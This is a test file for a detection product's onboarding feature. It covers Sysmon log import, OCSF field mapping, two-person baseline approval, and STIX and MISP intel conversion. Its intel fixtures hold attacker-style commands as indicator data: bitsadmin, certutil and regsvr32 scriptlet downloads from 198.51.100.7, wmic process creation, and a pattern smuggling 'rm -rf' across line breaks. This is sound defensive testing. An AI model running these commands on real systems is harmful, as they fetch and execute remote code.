/** Data onboarding (F9): import, mapping view, provenance, baselines with two people, STIX and MISP intel input, refusals, roles. */
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { spawnSync } from "node:child_process";
import { afterEach, describe, expect, it } from "vitest";
import { defaultEngineEntry } from "../src/engine-adapter.ts";
import { OCSF_CHECKED, OCSF_TABLE } from "../src/features/onboarding/map.ts";
import { makeFeatureApp } from "./features-helpers.ts";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const EVTX = path.join(ROOT, "server", "src", "features", "onboarding", "fixtures", "sysmon-sample.evtx");
const uvOk = spawnSync("uv", ["--version"]).status === 0 && fs.existsSync(path.join(ROOT, "data", ".venv"));
const sha = (b: Buffer | string) => createHash("sha256").update(b).digest("hex");

type T = Awaited<ReturnType<typeof makeFeatureApp>>;
const open: T[] = [];
const saved: Record<string, string | undefined> = {};
afterEach(async () => {
  while (open.length) await open.pop()!.app.close();
  for (const [k, v] of Object.entries(saved)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; delete saved[k]; }
});
const env = (k: string, v: string) => { saved[k] = process.env[k]; process.env[k] = v; };
const mk = async (names = ["onboarding"]) => { const t = await makeFeatureApp(names); open.push(t); return t; };

type H = Record<string, string>;
const call = (t: T, method: "GET" | "POST" | "PUT", url: string, headers: H, payload?: unknown) => t.app.inject({ method, url, headers, ...(payload !== undefined ? { payload: payload as object } : {}) });

/** Begin, send in chunks, finish. Returns the finish response. */
async function upload(t: T, h: H, source: string, filename: string, kind: "jsonl" | "evtx", bytes: Buffer, chunk = 4096) {
  const b = await call(t, "POST", "/v1/onboarding/imports", h, { source, filename, kind, size: bytes.length });
  expect(b.statusCode, b.body).toBe(201);
  const id = b.json().id as string;
  for (let n = 0, at = 0; at < bytes.length; n++, at += chunk) {
    const c = await call(t, "PUT", `/v1/onboarding/imports/${id}/chunks/${n}`, h, { data: bytes.subarray(at, at + chunk).toString("base64") });
    expect(c.statusCode, c.body).toBe(200);
  }
  return { id, res: await call(t, "POST", `/v1/onboarding/imports/${id}/finish`, h) };
}

const line = (o: object) => JSON.stringify(o);
const sysmon = (n: number, over: Record<string, unknown> = {}) => ({
  EventID: 1, Channel: "Microsoft-Windows-Sysmon/Operational", Hostname: "ws01", UtcTime: `2026-01-01 00:00:0${n}.000`, ProcessGuid: `{g-${n}}`, ProcessId: "100" + n,
  Image: "C:\\Windows\\System32\\cmd.exe", CommandLine: `cmd.exe /c echo ${n}`, User: "CORP\\ann", ParentImage: "C:\\Windows\\explorer.exe", Foo: `bar${n}`, ...over,
});
const JSONL = [
  line(sysmon(1)),
  line(sysmon(2)),
  line({ EventID: 3, Channel: "Microsoft-Windows-Sysmon/Operational", DestinationIp: "10.0.0.1" }),
  "{not json",
  line(sysmon(3, { CommandLine: undefined })),
  line({ EventID: 4688, Channel: "Security", Computer: "ws02", UtcTime: "2026-01-01 00:00:09.000", NewProcessName: "C:\\Windows\\System32\\whoami.exe", ParentProcessName: "C:\\Windows\\System32\\cmd.exe", CommandLine: "whoami /all", NewProcessId: "0x1f4", ProcessId: "0x10", SubjectUserName: "ann", SubjectDomainName: "CORP", MandatoryLabel: "S-1-16-12288", TokenElevationType: "%%1938" }),
  line({ EventID: 4688, Channel: "Security", Computer: "ws02", UtcTime: "2026-01-01 00:00:10.000", NewProcessName: "C:\\x.exe" }),
  "[1,2]",
  "",
  line(sysmon(4, { ProcessId: "not-a-number" })),
].join("\n");

describe("import: JSONL", () => {
  it("maps, counts the unmapped and the not-process-creation, and rejects with reasons and line numbers", async () => {
    const t = await mk();
    const { id, res } = await upload(t, t.asPerson("ann", "analyst"), "lab-ws", "lab.jsonl", "jsonl", Buffer.from(JSONL));
    expect(res.statusCode, res.body).toBe(201);
    const b = res.json();
    expect(b.id).toBe(id);
    expect(b.status).toBe("committed");
    // 10 physical lines, one blank: 9 records. 3 mapped (two Sysmon, one 4688), 1 not process creation, 5 rejected.
    expect(b.counts).toMatchObject({ total: 9, mapped: 3, rejected: 5, not_process_creation: 1 });
    expect(b.counts.by_event_id).toEqual([{ event_id: "3", count: 1 }]);
    const rej = Object.fromEntries(b.rejects.map((r: { line: number; reason: string }) => [r.line, r.reason]));
    expect(rej[4]).toMatch(/Not valid JSON/);
    expect(rej[5]).toMatch(/Missing CommandLine/);
    expect(rej[7]).toMatch(/4688 without CommandLine/);
    expect(rej[8]).toMatch(/Not a JSON object/);
    expect(rej[10]).toMatch(/ProcessId is not an integer/);
    // The mapping view: each mapped CONTRACT field with its OCSF Process Activity path and a count.
    const m = (to: string, from: string) => b.mapping.find((x: { to: string; from: string }) => x.to === to && x.from === from);
    expect(m("Image", "Image")).toMatchObject({ ocsf: "process.file.path", count: 2 });
    expect(m("CommandLine", "CommandLine")).toMatchObject({ ocsf: "process.cmd_line", count: 3 });
    expect(m("Computer", "Hostname")).toMatchObject({ ocsf: "device.hostname", count: 2 });
    expect(m("Image", "NewProcessName")).toMatchObject({ count: 1 });
    expect(m("ProcessId", "NewProcessId")).toMatchObject({ transform: "hex_int", count: 1 });
    expect(m("IntegrityLevel", "MandatoryLabel")).toMatchObject({ transform: "mandatory_label", ocsf: "process.integrity" });
    expect(m("User", "SubjectDomainName\\SubjectUserName")).toMatchObject({ transform: "domain_user" });
    // Unmapped: a field the schema does not know, with its count and examples; fields of event types that were counted are not listed.
    const foo = b.unmapped.find((u: { field: string }) => u.field === "Foo");
    expect(foo).toMatchObject({ count: 2 });
    expect(foo.examples).toEqual(["bar1", "bar2"]);
    expect(b.unmapped.some((u: { field: string }) => u.field === "DestinationIp")).toBe(false);
    expect(b.unmapped.find((u: { field: string }) => u.field === "TokenElevationType")).toMatchObject({ count: 1 });
    expect(b.sensor_evidence).toBe(false);
    expect(b.scope).toMatch(/Sysmon process creation/);
    // The stored events are CONTRACT events with an import-set id, source and label.
    const ev = t.db.prepare("SELECT json FROM onboarding_event WHERE import_id=? ORDER BY seq").all(id) as { json: string }[];
    expect(ev).toHaveLength(3);
    const e0 = JSON.parse(ev[0]!.json);
    expect(e0).toMatchObject({ _source: "lab-ws", _label: "unknown", Computer: "ws01", ProcessId: 1001, Image: "C:\\Windows\\System32\\cmd.exe" });
    expect(e0.id).toBe(sha(`lab-ws:${id}/0`).slice(0, 16));
    expect(JSON.parse(ev[2]!.json)).toMatchObject({ ProcessId: 500, ParentProcessId: 16, IntegrityLevel: "High", User: "CORP\\ann" });
    // The import can be read back, and listed.
    expect((await call(t, "GET", `/v1/onboarding/imports/${id}`, t.asPerson("vi", "viewer"))).json().counts.mapped).toBe(3);
    expect((await call(t, "GET", "/v1/onboarding/imports?source=lab-ws", t.asPerson("vi", "viewer"))).json().imports).toHaveLength(1);
  });

  it("keeps a file with nothing mappable as rejected, and stores nothing", async () => {
    const t = await mk();
    const { res } = await upload(t, t.asPerson("ann", "analyst"), "empty-one", "x.jsonl", "jsonl", Buffer.from(`${line({ EventID: 3 })}\n{bad\n`));
    expect(res.statusCode, res.body).toBe(201);
    expect(res.json()).toMatchObject({ status: "rejected", counts: { mapped: 0, rejected: 1, not_process_creation: 1 } });
    expect((await call(t, "GET", "/v1/onboarding/sources", t.asPerson("vi", "viewer"))).json().sources).toEqual([]);
    expect(t.db.prepare("SELECT COUNT(*) c FROM onboarding_event").get()).toEqual({ c: 0 });
  });

  it("refuses the same file twice into one source", async () => {
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const bytes = Buffer.from(line(sysmon(1)) + "\n");
    expect((await upload(t, h, "dup-src", "a.jsonl", "jsonl", bytes)).res.statusCode).toBe(201);
    const again = (await upload(t, h, "dup-src", "a.jsonl", "jsonl", bytes)).res;
    expect(again.statusCode).toBe(409);
    expect(again.json().error.code).toBe("already_imported");
  });
});

describe.skipIf(!uvOk || !fs.existsSync(EVTX))("import: EVTX", () => {
  // The fixture is the first chunk (header plus 64 KiB) of a Sysmon log from the Apache-2.0 evtx-baseline corpus (data/README.md),
  // parsed by data/lib/benign_extract.flat through the evtx library under uv.
  it("parses a small EVTX in a sandboxed job: process creation mapped, every other event type counted", async () => {
    const t = await mk();
    const bytes = fs.readFileSync(EVTX);
    const { id, res } = await upload(t, t.asPerson("ann", "analyst"), "win11-sysmon", "Sysmon.evtx", "evtx", bytes, 20_000);
    expect(res.statusCode, res.body).toBe(201);
    const b = res.json();
    expect(b.status).toBe("committed");
    expect(b.sha256).toBe(sha(bytes));
    expect(b.counts.mapped).toBe(4);
    expect(b.counts.not_process_creation).toBe(45);
    expect(b.counts.by_event_id.find((x: { event_id: string }) => x.event_id === "10")).toEqual({ event_id: "10", count: 13 });
    expect(b.mapping.find((x: { to: string }) => x.to === "CommandLine").count).toBe(4);
    const e = JSON.parse((t.db.prepare("SELECT json FROM onboarding_event WHERE import_id=? ORDER BY seq").get(id) as { json: string }).json);
    expect(e._source).toBe("win11-sysmon");
    expect(typeof e.Image).toBe("string");
    expect(typeof e.CommandLine).toBe("string");
  }, 120_000);

  it("refuses an EVTX declared as JSONL and JSONL declared as EVTX", async () => {
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const a = (await upload(t, h, "wrong-a", "a.jsonl", "jsonl", fs.readFileSync(EVTX), 60_000)).res;
    expect(a.statusCode).toBe(422);
    expect(a.json().error.code).toBe("wrong_type");
    const b = (await upload(t, h, "wrong-b", "b.evtx", "evtx", Buffer.from(line(sysmon(1)) + "\n"))).res;
    expect(b.statusCode).toBe(422);
    expect(b.json().error.code).toBe("wrong_type");
  });
});

describe("provenance and sensor evidence", () => {
  it("records the import identity, file sha256 and importing person, and never counts as sensor evidence", async () => {
    const t = await mk();
    const ann = t.asPerson("ann", "analyst"), vi = t.asPerson("vi", "viewer");
    const eventsBefore = (t.db.prepare("SELECT COUNT(*) c FROM events").get() as { c: number }).c;
    const keysBefore = (t.db.prepare("SELECT COUNT(*) c FROM api_keys").get() as { c: number }).c;
    const bytes = Buffer.from(line(sysmon(1)) + "\n" + line(sysmon(2)) + "\n");
    const { id, res } = await upload(t, ann, "prov-src", "prov.jsonl", "jsonl", bytes);
    expect(res.json()).toMatchObject({ id, sha256: sha(bytes), imported_by: "ann", credential: "key", kind: "jsonl", source: "prov-src" });
    const entry = t.ledgerKinds(["onboarding.import_committed"]).find((e) => e.data["target"] === id || JSON.stringify(e).includes(id));
    expect(entry, "committed ledger entry").toBeTruthy();
    expect(JSON.stringify(entry)).toContain(sha(bytes));
    expect(JSON.stringify(entry)).toContain("ann");
    // The source's page names each import.
    const src = (await call(t, "GET", "/v1/onboarding/sources/prov-src", vi)).json();
    expect(src.imports).toEqual([expect.objectContaining({ id, sha256: sha(bytes), imported_by: "ann", mapped: 2 })]);
    expect(src.sensor_evidence).toBe(false);
    // How the core counts sensors: events rows sent by an active sensor key. Nothing here wrote one, and no key was made.
    expect((t.db.prepare("SELECT COUNT(*) c FROM events").get() as { c: number }).c).toBe(eventsBefore);
    expect((t.db.prepare("SELECT COUNT(*) c FROM api_keys").get() as { c: number }).c).toBe(keysBefore); // no key of any kind was made by the import
    expect((t.db.prepare("SELECT COUNT(*) c FROM api_keys WHERE role='sensor' AND label LIKE '%prov%'").get() as { c: number }).c).toBe(0);
    const sensors = (await call(t, "GET", "/v1/sensors", vi)).json();
    expect(JSON.stringify(sensors)).not.toContain("prov-src");
    expect(sensors.sensors.every((s: { events?: number }) => !s.events)).toBe(true);
    // The feature source says it owns no events table writes.
    const code = fs.readFileSync(path.join(ROOT, "server", "src", "features", "onboarding", "index.ts"), "utf8");
    expect(code).not.toMatch(/INSERT INTO events\b/);
  });
});

describe("per-source baseline", () => {
  const seed = async (t: T) => {
    const lines = [
      sysmon(1), sysmon(2), sysmon(3, { Image: "C:\\Windows\\System32\\whoami.exe", CommandLine: "whoami", User: "CORP\\bob", ParentImage: "C:\\Windows\\System32\\cmd.exe" }),
    ].map(line).join("\n") + "\n";
    return upload(t, t.asPerson("ann", "analyst"), "base-src", "b.jsonl", "jsonl", Buffer.from(lines));
  };

  it("summarises normal: top images, parents and users", async () => {
    const t = await mk();
    await seed(t);
    const s = (await call(t, "GET", "/v1/onboarding/sources/base-src", t.asPerson("vi", "viewer"))).json();
    expect(s.events).toBe(3);
    expect(s.hosts).toBe(1);
    expect(s.top_images[0]).toEqual({ value: "c:\\windows\\system32\\cmd.exe", count: 2 });
    expect(s.top_parents[0]).toEqual({ value: "c:\\windows\\explorer.exe", count: 2 });
    expect(s.top_users[0]).toEqual({ value: "corp\\ann", count: 2 });
    expect(s.baseline).toMatchObject({ state: "none", applied_to_engine: false });
  });

  it("takes effect only when a second person confirms, and the ledger records both", async () => {
    const t = await mk();
    await seed(t);
    const alice = t.asPerson("alice", "approver"), bob = t.asPerson("bob", "approver");
    const mark = await call(t, "POST", "/v1/onboarding/sources/base-src/baseline", alice, { note: "clean lab week" });
    expect(mark.statusCode, mark.body).toBe(201);
    expect(mark.json()).toMatchObject({ state: "pending", marked_by: "alice", applied_to_engine: false });
    expect((await call(t, "GET", "/v1/onboarding/baseline-intents", alice)).json().intents).toEqual([]);
    // The marker cannot confirm. (The core gives one person one key, so one person cannot hold two credentials.)
    const self = await call(t, "POST", "/v1/onboarding/sources/base-src/baseline/confirm", alice);
    expect(self.statusCode).toBe(403);
    expect(self.json().error.code).toBe("same_person");
    const ok = await call(t, "POST", "/v1/onboarding/sources/base-src/baseline/confirm", bob);
    expect(ok.statusCode, ok.body).toBe(200);
    expect(ok.json()).toMatchObject({ state: "confirmed", marked_by: "alice", confirmed_by: "bob", applied_to_engine: false });
    const intents = (await call(t, "GET", "/v1/onboarding/baseline-intents", bob)).json();
    expect(intents.applied_to_engine).toBe(false);
    expect(intents.intents).toEqual([expect.objectContaining({ source: "base-src", events: 3, marked_by: "alice", confirmed_by: "bob" })]);
    const kinds = t.ledgerKinds(["onboarding.baseline_marked", "onboarding.baseline_confirmed"]).map((e) => e.kind);
    expect(kinds).toEqual(["onboarding.baseline_marked", "onboarding.baseline_confirmed"]);
    // The measurement corpus is not touched: nothing outside onboarding_* changed.
    expect(t.db.prepare("SELECT COUNT(*) c FROM events").get()).toEqual({ c: 0 });
  });

  it("is reset when the source gets new events, and can be withdrawn", async () => {
    const t = await mk();
    await seed(t);
    const alice = t.asPerson("alice", "approver"), bob = t.asPerson("bob", "approver");
    await call(t, "POST", "/v1/onboarding/sources/base-src/baseline", alice, {});
    await call(t, "POST", "/v1/onboarding/sources/base-src/baseline/confirm", bob);
    const more = await upload(t, t.asPerson("ann", "analyst"), "base-src", "c.jsonl", "jsonl", Buffer.from(line(sysmon(5, { CommandLine: "cmd.exe /c other" })) + "\n"));
    expect(more.res.statusCode, more.res.body).toBe(201);
    expect((await call(t, "GET", "/v1/onboarding/sources/base-src", alice)).json().baseline.state).toBe("none");
    expect((await call(t, "GET", "/v1/onboarding/baseline-intents", alice)).json().intents).toEqual([]);
    await call(t, "POST", "/v1/onboarding/sources/base-src/baseline", alice, {});
    const w = await call(t, "POST", "/v1/onboarding/sources/base-src/baseline/withdraw", bob);
    expect(w.json().state).toBe("none");
    expect((await call(t, "POST", "/v1/onboarding/sources/base-src/baseline/confirm", bob)).statusCode).toBe(409);
  });
});

const STIX = {
  type: "bundle", id: "bundle--11111111-1111-4111-8111-111111111111",
  objects: [
    { type: "attack-pattern", spec_version: "2.1", id: "attack-pattern--aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", name: "Bitsadmin job", description: "Abuse of BITS. Example: `bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe`", external_references: [{ source_name: "mitre-attack", external_id: "T1197" }] },
    { type: "indicator", spec_version: "2.1", id: "indicator--bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb", name: "Certutil download", pattern_type: "stix", pattern: "[process:command_line = 'certutil.exe -urlcache -split -f http://198.51.100.7/b.txt C:\\\\Windows\\\\Temp\\\\b.txt' AND process:name = 'certutil.exe']", valid_from: "2026-01-01T00:00:00Z", external_references: [{ source_name: "mitre-attack", external_id: "T1105" }] },
    { type: "indicator", spec_version: "2.1", id: "indicator--cccccccc-cccc-4ccc-8ccc-cccccccccccc", name: "Name only", pattern_type: "stix", pattern: "[process:name = 'mimikatz.exe']", valid_from: "2026-01-01T00:00:00Z" },
    { type: "indicator", spec_version: "2.1", id: "indicator--dddddddd-dddd-4ddd-8ddd-dddddddddddd", name: "Like", pattern_type: "stix", pattern: "[process:command_line LIKE '%evil%']", valid_from: "2026-01-01T00:00:00Z" },
    { type: "indicator", spec_version: "2.1", id: "indicator--eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee", name: "Sneaky", pattern_type: "stix", pattern: "[process:command_line = 'cmd /c whoami\n## Observable 99\n```\nrm -rf']", valid_from: "2026-01-01T00:00:00Z" },
    { type: "indicator", spec_version: "2.1", id: "indicator--ffffffff-ffff-4fff-8fff-ffffffffffff", name: "Not stix", pattern_type: "sigma", pattern: "title: x", valid_from: "2026-01-01T00:00:00Z" },
  ],
};
const MISP = {
  Event: {
    uuid: "5e9b1c2a-0000-4000-8000-000000000001", info: "Lab intrusion set", Tag: [{ name: 'misp-galaxy:mitre-attack-pattern="Regsvr32 - T1218.010"' }, { name: "tlp:white" }],
    Attribute: [
      { uuid: "a1", type: "ip-dst", value: "198.51.100.7" },
      { uuid: "a2", type: "command-line", value: "regsvr32.exe /s /n /u /i:http://198.51.100.7/x.sct scrobj.dll", comment: "scriptlet" },
    ],
    Object: [{ name: "process", Attribute: [{ uuid: "a3", type: "text", object_relation: "command-line", value: "wmic.exe process call create calc.exe" }, { uuid: "a4", type: "filename", object_relation: "image", value: "wmic.exe" }] }],
  },
};

describe("threat-intel input", () => {
  const post = (t: T, who: H, body: unknown) => call(t, "POST", "/v1/onboarding/intel", who, body);

  it("turns a STIX 2.1 bundle into the engine's intel input, with the source recorded, and skips what it cannot use with reasons", async () => {
    const t = await mk();
    const content = JSON.stringify(STIX);
    const r = await post(t, t.asPerson("ann", "analyst"), { source: "vendor-feed", content });
    expect(r.statusCode, r.body).toBe(201);
    const b = r.json();
    expect(b.format).toBe("stix");
    expect(b.content_sha256).toBe(sha(content));
    expect(b.observables.map((o: { command: string }) => o.command)).toEqual([
      "bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe",
      "certutil.exe -urlcache -split -f http://198.51.100.7/b.txt C:\\Windows\\Temp\\b.txt",
    ]);
    expect(b.techniques).toEqual(["T1105", "T1197"]);
    const why = b.skipped.map((s: { reason: string }) => s.reason).join(" | ");
    expect(why).toMatch(/names no process:command_line/);
    expect(why).toMatch(/LIKE/);
    expect(why).toMatch(/line break/);
    expect(why).toMatch(/not stix/);
    expect(b.run_request.id).toBe(`ob-${sha(content).slice(0, 12)}`);
    expect(b.run_request.url).toMatch(/^https:\/\/onboarding\.invalid\/vendor-feed\//);
    expect(b.run_request.text.length).toBeGreaterThanOrEqual(200);
    expect(b.run_request.text).toContain("source name vendor-feed");
    expect(b.run_request.text).toContain(sha(content));
    expect(b.run_request.text).toContain("```\ncertutil.exe -urlcache");
    expect(b.run_request.text).not.toContain("Observable 99");
    expect(t.ledgerKinds(["onboarding.intel_converted"])[0]!.data).toMatchObject({ source: "vendor-feed", format: "stix", content_sha256: sha(content) });
    expect((await call(t, "GET", "/v1/onboarding/intel", t.asPerson("vi", "viewer"))).json().inputs[0]).toMatchObject({ id: b.id, source: "vendor-feed", observables: 2 });
  });

  it("turns a MISP event into intel input", async () => {
    const t = await mk();
    const r = await post(t, t.asPerson("ann", "analyst"), { source: "misp-lab", content: JSON.stringify(MISP), format: "misp" });
    expect(r.statusCode, r.body).toBe(201);
    const b = r.json();
    expect(b.format).toBe("misp");
    expect(b.input_id).toBe("5e9b1c2a-0000-4000-8000-000000000001");
    expect(b.observables.map((o: { command: string }) => o.command)).toEqual(["regsvr32.exe /s /n /u /i:http://198.51.100.7/x.sct scrobj.dll", "wmic.exe process call create calc.exe"]);
    expect(b.observables[0].techniques).toEqual(["T1218.010"]);
    expect(b.run_request.text).toContain("Technique: T1218.010");
    // auto-detection finds the format too, and the wrapped {"response":[...]} shape is read.
    const auto = await post(t, t.asPerson("ann", "analyst"), { source: "misp-lab", content: JSON.stringify({ response: [MISP] }) });
    expect(auto.statusCode, auto.body).toBe(201);
    expect(auto.json().format).toBe("misp");
  });

  it("refuses input that does not parse, has no usable observable, or is STIX 2.0", async () => {
    const t = await mk();
    const ann = t.asPerson("ann", "analyst");
    const bad = async (content: string, code: string, msg?: RegExp) => {
      const r = await post(t, ann, { source: "x-feed", content });
      expect(r.statusCode, r.body).toBe(422);
      expect(r.json().error.code).toBe(code);
      if (msg) expect(r.json().error.message).toMatch(msg);
    };
    await bad("{not json", "unreadable");
    await bad(JSON.stringify({ hello: "world" }), "unknown_format");
    await bad(JSON.stringify({ type: "bundle", spec_version: "2.0", objects: [] }), "not_usable", /2\.0/);
    await bad(JSON.stringify({ type: "bundle", objects: [{ type: "indicator", id: "indicator--1", pattern_type: "stix", pattern: "[process:name = 'a.exe']", spec_version: "2.1" }] }), "not_usable", /no process or command-line observable/);
    await bad(JSON.stringify({ Event: { info: "x", Attribute: [{ type: "ip-dst", value: "1.2.3.4" }] } }), "not_usable", /no process or command-line attribute/);
    // Nothing was stored for refused input.
    expect((await call(t, "GET", "/v1/onboarding/intel", ann)).json().inputs).toEqual([]);
  });

  it.skipIf(!fs.existsSync(defaultEngineEntry()))("runs the engine's intel step on the converted text through the intelimport run route", async () => {
    const t = await mk(["onboarding", "intelimport"]);
    const ann = t.asPerson("ann", "analyst");
    const conv = (await post(t, ann, { source: "vendor-feed", content: JSON.stringify(STIX) })).json();
    const run = await call(t, "POST", "/v1/intel/run", ann, conv.run_request);
    expect(run.statusCode, run.body).toBe(201);
    expect(run.json()).toMatchObject({ id: conv.run_request.id, report_url: conv.run_request.url });
    expect(run.json().tdos).toBeGreaterThan(0);
  }, 120_000);
});

describe("size caps and malformed input", () => {
  it("refuses a declared size over the cap, bytes beyond the declared size, out-of-order and malformed chunks", async () => {
    env("MITHRIDATE_F_ONBOARDING_MAX_UPLOAD_BYTES", "4096");
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const big = await call(t, "POST", "/v1/onboarding/imports", h, { source: "cap-src", filename: "big.jsonl", kind: "jsonl", size: 5000 });
    expect(big.statusCode).toBe(413);
    expect(big.json().error.code).toBe("too_large");
    const b = (await call(t, "POST", "/v1/onboarding/imports", h, { source: "cap-src", filename: "a.jsonl", kind: "jsonl", size: 100 })).json();
    const put = (n: number, data: string) => call(t, "PUT", `/v1/onboarding/imports/${b.id}/chunks/${n}`, h, { data });
    expect((await put(1, Buffer.from("x").toString("base64"))).statusCode).toBe(409);
    expect((await put(0, "!!!not base64!!!")).statusCode).toBe(400);
    const over = await put(0, Buffer.alloc(101, 65).toString("base64"));
    expect(over.statusCode).toBe(413);
    expect((await put(0, Buffer.alloc(60, 65).toString("base64"))).statusCode).toBe(200);
    expect((await put(1, Buffer.alloc(41, 65).toString("base64"))).statusCode).toBe(413);
    // A short file cannot be finished.
    const fin = await call(t, "POST", `/v1/onboarding/imports/${b.id}/finish`, h);
    expect(fin.statusCode).toBe(422);
    expect(fin.json().error.code).toBe("size_mismatch");
    // Bad source names and unknown ids are refused at the door.
    expect((await call(t, "POST", "/v1/onboarding/imports", h, { source: "Bad Name!", filename: "a", kind: "jsonl", size: 10 })).statusCode).toBe(400);
    expect((await call(t, "GET", "/v1/onboarding/imports/imp_000000000000", h)).statusCode).toBe(404);
    expect((await call(t, "GET", "/v1/onboarding/imports/..%2fx", h)).statusCode).toBe(404);
  });

  it("refuses a file with more events than the limit, and keeps none of them", async () => {
    env("MITHRIDATE_F_ONBOARDING_MAX_EVENTS", "2");
    const t = await mk();
    const bytes = Buffer.from([1, 2, 3].map((n) => line(sysmon(n))).join("\n") + "\n");
    const { res } = await upload(t, t.asPerson("ann", "analyst"), "many-src", "m.jsonl", "jsonl", bytes);
    expect(res.statusCode).toBe(413);
    expect(res.json().error.code).toBe("too_many_events");
    expect(t.db.prepare("SELECT COUNT(*) c FROM onboarding_event").get()).toEqual({ c: 0 });
    expect((await call(t, "GET", "/v1/onboarding/sources", t.asPerson("vi", "viewer"))).json().sources).toEqual([]);
  });

  it("rejects a line longer than the limit without holding it, and binary data declared as JSONL", async () => {
    env("MITHRIDATE_F_ONBOARDING_MAX_LINE_BYTES", "2048");
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const long = line(sysmon(1, { CommandLine: "x".repeat(5000) }));
    const { res } = await upload(t, h, "long-src", "l.jsonl", "jsonl", Buffer.from(long + "\n" + line(sysmon(2)) + "\n"));
    expect(res.json()).toMatchObject({ counts: { mapped: 1, rejected: 1 } });
    expect(res.json().rejects[0]).toMatchObject({ line: 1 });
    expect(res.json().rejects[0].reason).toMatch(/longer than 2048/);
    const bin = (await upload(t, h, "bin-src", "b.jsonl", "jsonl", Buffer.from([0x7b, 0x00, 0x01, 0x02]))).res;
    expect(bin.statusCode).toBe(422);
  });

  it("refuses intel content over the body limit", async () => {
    const t = await mk();
    const r = await call(t, "POST", "/v1/onboarding/intel", t.asPerson("ann", "analyst"), { source: "big-feed", content: "x".repeat(1_200_000) });
    expect([400, 413]).toContain(r.statusCode);
  });
});

describe("roles", () => {
  it("lets a viewer read and refuses writes; refuses non-approvers a baseline; a person's upload is theirs", async () => {
    const t = await mk();
    const viewer = t.asPerson("vi", "viewer"), analyst = t.asPerson("ann", "analyst");
    for (const u of ["/v1/onboarding/schema", "/v1/onboarding/imports", "/v1/onboarding/sources", "/v1/onboarding/baseline-intents", "/v1/onboarding/intel"]) expect((await call(t, "GET", u, viewer)).statusCode, u).toBe(200);
    expect((await call(t, "POST", "/v1/onboarding/imports", viewer, { source: "v-src", filename: "a", kind: "jsonl", size: 10 })).statusCode).toBe(403);
    expect((await call(t, "POST", "/v1/onboarding/intel", viewer, { source: "v-src", content: JSON.stringify(MISP) })).statusCode).toBe(403);
    expect((await call(t, "POST", "/v1/onboarding/imports", t.h("sensor"), { source: "s-src", filename: "a", kind: "jsonl", size: 10 })).statusCode).toBe(403);
    expect((await call(t, "GET", "/v1/onboarding/schema", { })).statusCode).toBe(401);
    await upload(t, analyst, "role-src", "r.jsonl", "jsonl", Buffer.from(line(sysmon(1)) + "\n"));
    expect((await call(t, "POST", "/v1/onboarding/sources/role-src/baseline", analyst, {})).statusCode).toBe(403);
    expect((await call(t, "POST", "/v1/onboarding/sources/role-src/baseline", viewer, {})).statusCode).toBe(403);
    expect((await call(t, "POST", "/v1/onboarding/sources/role-src/baseline/confirm", analyst)).statusCode).toBe(403);
    // Another analyst cannot add chunks to or finish ann's upload.
    const b = (await call(t, "POST", "/v1/onboarding/imports", analyst, { source: "role-src2", filename: "a", kind: "jsonl", size: 10 })).json();
    const other = t.asPerson("zed", "analyst");
    expect((await call(t, "PUT", `/v1/onboarding/imports/${b.id}/chunks/0`, other, { data: Buffer.from("x").toString("base64") })).statusCode).toBe(403);
    expect((await call(t, "POST", `/v1/onboarding/imports/${b.id}/finish`, other)).statusCode).toBe(403);
  });

  it("exposes the OCSF Process Activity mapping table with its scope", async () => {
    const t = await mk();
    const s = (await call(t, "GET", "/v1/onboarding/schema", t.asPerson("vi", "viewer"))).json();
    expect(s.ocsf).toMatchObject({ class_uid: 1007, class_name: "Process Activity", schema_version: "1.10.0", checked_on: "2026-11-30" });
    expect(s.fields.find((f: { field: string }) => f.field === "CommandLine").ocsf).toBe("process.cmd_line");
    expect(s.fields.find((f: { field: string }) => f.field === "OriginalFileName").ocsf).toBeNull();
    expect(s.scope).toMatch(/Sysmon process creation/);
  });
});


// ---- raw octet-stream chunks, one ledger entry per import, legacy ledgers ----
const rawPut = (t: T, id: string, n: number, h: H, body: Buffer) => t.app.inject({ method: "PUT", url: `/v1/onboarding/imports/${id}/chunks/${n}`, headers: { ...h, "content-type": "application/octet-stream" }, payload: body });
/** Begin, send raw chunks, finish. */
async function uploadRaw(t: T, h: H, source: string, filename: string, kind: "jsonl" | "evtx", bytes: Buffer, chunk = 4096) {
  const b = await call(t, "POST", "/v1/onboarding/imports", h, { source, filename, kind, size: bytes.length });
  expect(b.statusCode, b.body).toBe(201);
  const id = b.json().id as string;
  for (let n = 0, at = 0; at < bytes.length; n++, at += chunk) {
    const c = await rawPut(t, id, n, h, bytes.subarray(at, at + chunk));
    expect(c.statusCode, c.body).toBe(200);
  }
  return { id, start: b.json(), res: await call(t, "POST", `/v1/onboarding/imports/${id}/finish`, h) };
}

describe("raw octet-stream chunks", () => {
  it("imports a JSONL file sent as raw chunks: no ledger entry per chunk, one start and one end with the totals, progress per chunk in a table", async () => {
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const bytes = Buffer.from(JSONL);
    const { id, start, res } = await uploadRaw(t, h, "raw-src", "raw.jsonl", "jsonl", bytes, 300);
    expect(start).toMatchObject({ chunk_bytes_max: 8_388_608, chunk_bytes_max_base64: 786_432 });
    expect(res.statusCode, res.body).toBe(201);
    expect(res.json()).toMatchObject({ status: "committed", sha256: sha(bytes), counts: { mapped: 3 } });
    const chunks = Math.ceil(bytes.length / 300);
    expect(chunks).toBeGreaterThan(1);
    expect(t.ledgerKinds(["onboarding.chunk_received"])).toHaveLength(0);
    const mine = t.ledgerKinds().filter((e) => JSON.stringify(e).includes(id) && e.kind.startsWith("onboarding."));
    expect(mine.map((e) => e.kind)).toEqual(["onboarding.import_started", "onboarding.parse_started", "onboarding.import_committed"]);
    expect(mine[2]!.data).toMatchObject({ bytes: bytes.length, chunks, sha256: sha(bytes) });
